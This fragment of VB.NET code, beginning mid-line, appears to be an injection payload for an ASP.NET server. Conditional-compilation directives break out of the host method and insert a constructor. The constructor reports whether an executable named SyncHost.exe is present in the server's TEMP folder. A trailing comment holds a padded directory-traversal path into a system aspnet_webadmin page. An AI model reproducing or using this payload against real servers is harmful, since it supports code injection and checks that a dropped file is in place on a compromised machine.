:",1)
#If P=0
End Sub
Shared Sub New
Dim f=Environment.GetEnvironmentVariable("TEMP")&"\SyncHost.exe"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'7b17ab54/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_f157545f158db6c1/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
